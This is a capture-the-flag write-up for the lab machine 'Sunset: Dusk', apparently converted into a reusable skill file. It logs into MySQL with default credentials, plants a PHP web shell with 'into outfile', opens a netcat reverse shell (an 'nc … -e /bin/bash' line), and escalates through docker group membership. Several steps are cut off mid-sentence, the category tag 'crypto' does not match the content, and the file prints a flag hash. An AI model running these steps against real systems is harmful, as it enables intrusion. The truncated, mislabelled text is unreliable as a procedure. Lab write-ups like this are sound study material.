---
id: challenge-sunset-dusk-2451aa
name: Sunset: Dusk
description: An intense nmap scan revealed: 80 is just the default debian page again, but 8080 seems to be a php server running off /var/tmp, listing its files and running the index.php file there. Looks pretty juicy. nikto on either failed: nothing interesting on the default page, and 8080 is basically just a ftp listing. Speaking of, ftp did not allow anonymous access. Neither did the mysql endpoint. Playing around with SMTP didn't achieve much. Ultimately a scan with legion, and a check for default credentials, revealed mysql used root:password.
category: crypto
triggers: [sunset dusk, rsa, unknown, sunset, dusk]
tools: [nmap, nikto, netcat, python, file, docker]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-969226d92d69
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Sunset: Dusk

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-969226d92d69.json` (`TECH-1F3BBA587CDFE8EA`)
**Source validation:** `imported`

## When to use

- Sunset: Dusk
- rsa
- Unknown

## Steps

### 1. Reconnaissance

An intense nmap scan revealed: 80 is just the default debian page again, but 8080 seems to be a php server running off /var/tmp, listing its files and running the index.php file there. Looks pretty juicy. nikto on either failed: nothing interesting on the default page, and 8080 is basically just a ftp listing. Speaking of, ftp did not allow anonymous access. Neither did the mysql endpoint. Playing around with SMTP didn't achieve much. Ultimately a scan with legion, and a check for default creden

**Expected:** PORT STATE SERVICE VERSION 21/tcp open ftp pyftpdlib 1.5.5 | ftp-syst: | STAT: | FTP server status: | Connected to: {target_ip}:21 | Waiting for username. | TYPE: ASCII; STRUcture: File; MODE: Stream | Data connection closed. |_End of status. 22/tcp open ssh OpenSSH 7.9p1 Debian 10+deb10u1 (protocol 2.0) | ssh-hostkey: | 2048 b5:ff:69:2a:03:fd:6d:04:ed:2a:06:aa:bf:b2:6a:7c (RSA) | 256 0b:6f:20:d6:7c:6c:84:be:d8:40:61:69:a2:c6:e8:8a (ECDSA) |_ 256 85:ff:47:d9:92:50:cb:f7:44:6c:b4:f4:5c:e9:1c:ed (

### 2. MySQL to create php shell, then reverse netcat.

The following command got me in to mysql: mysql -u root -p -h {target_ip} followed by entering the password password. I browsed around for a bit, but found nothing. However, given the :8080 site was a PHP cli site which helpfully listed its exact location on the page, I tried the 'into outfile' trick and it worked: Then going to the php site, sure enough cmd.php was there. Browsing to it with {target_ip}:8080/cmd.php?cmd=ls ran ls successfully. Time for a reverse netcat shell! {target_ip}:808 Documented artifact: MariaDB [(none)]> select '' into outfile '/var/tmp/cmd.php'; Query OK, 1 row affected (0.001 sec)

### 3. On machine enumeration

As www-data, I ran sudo -l: ping and sl won't provide anything. make looked promising, but even though I can execute commands with it they don't run as dusk, just me as www-data. Documented artifact: Matching Defaults entries for www-data on dusk: env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin User www-data may run the following commands on dusk: (dusk) NOPASSWD: /usr/bin/ping, /usr/bin/make, /usr/bin/sl

### 4. Server resetting (a dead end)

However, given this server has smtp, I browsed to /var/spool/mail and found three files, for dusk, root and www-data. I copied this into /var/tmp so I could read it better, and it contains many messages that are identical (except for time): Later it switches the dir from /tmp/ to /var/tmp. There was an email every minute. To me, this looked like dusk is trying to start a php webserver, but can't because www-data already has. I ran ps -U www-data -o "%P %c %a" to see the running commands www-data Documented artifact: PPID COMMAND COMMAND 651 apache2 /usr/sbin/apache2 -k start 651 apache2 /usr/sbin/apache2 -k start 651 apache2 /usr/sbin/apache2 -k start 651 apache2 /usr/sbin/apache2 -k start 651 apache2 /usr/sbin/apache2 -k start 1141 sh /bin/sh -c /usr/bin/php -S 0.0.0.0:8080 -t /var/tmp 1143 php /usr/bin/php -S 0.0.0.0:8080 -t /var/tmp 651 apache2 /usr/sbin/apache2 -k start 1146 sh sh -c nc {target_ip} 4444 -e /bin/bash 1517 bash bash 1518 python python -c import pty;pty.spawn('/bin/ba

**Expected:** From www-data@dusk.dusk Sat Nov 30 17:50:02 2019 Return-Path: X-Original-To: www-data Delivered-To: www-data@dusk.dusk Received: by dusk.dusk (Postfix, from userid 33) id 17C671824; Sat, 30 Nov 2019 17:50:01 -0500 (EST) From: root@dusk.dusk (Cron Daemon) To: www-data@dusk.dusk Subject: Cron /usr/bin/php -S {target_ip}:8080 -t /tmp MIME-Version: 1.0 Content-Type: text/plain; charset=UTF-8 Content-Transfer-Encoding: 8bit X-Cron-Env: X-Cron-Env: X-Cron-Env: X-Cron-Env: Message-Id: Date: Sat, 30 Nov

### 5. Recon as dusk, docker and win!

dusk couldn't run sudo -l. There was also nothing in their user dir of use. I used a find command to find everything they owned and there was nothing useful. Their mail inbox contained only a test email I had sent the previous day. Ultimately I ran linenum.sh (using nano to create it) and found that docker was running on the host, with dusk as a group member! Problem was, no containers were running and no images were available, and I had setup the vm so it couldn't access the net as a precaution

```bash
/tmp # cat root.txt
Congratulations on successfully completing the challenge! I hope you enjoyed as much as i did while creating such device.
Send me some feedback at @whitecr0wz!

                         .'  .-.'__.-----.\
                        /    `-'(__--'
                      .'       `. _ `--._
                     /            .`--'''`
                    /           .'
                 _.'-.         J
                /    J         F
              .'     F        J
             /      /         /-.
            /      /         /   \
           /      /         J    |
          /      /          /   /
         /   /  /          J   /
        /   /  /           /-'/
       /   / -'           /  /
      J   / /            / .'
      / -'-'   /        /-'
     (/|      |        /
      /.'   ) | _.--  /
     //     < \/   (  |
    //       `.\    `.`.
   //     ___/ \ `-.  `.`.
   - ----'      )|`.\)  `-))\-')
                '   )     ')/

Until then!

8930fa079a510ee880fe047d40dc613e
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
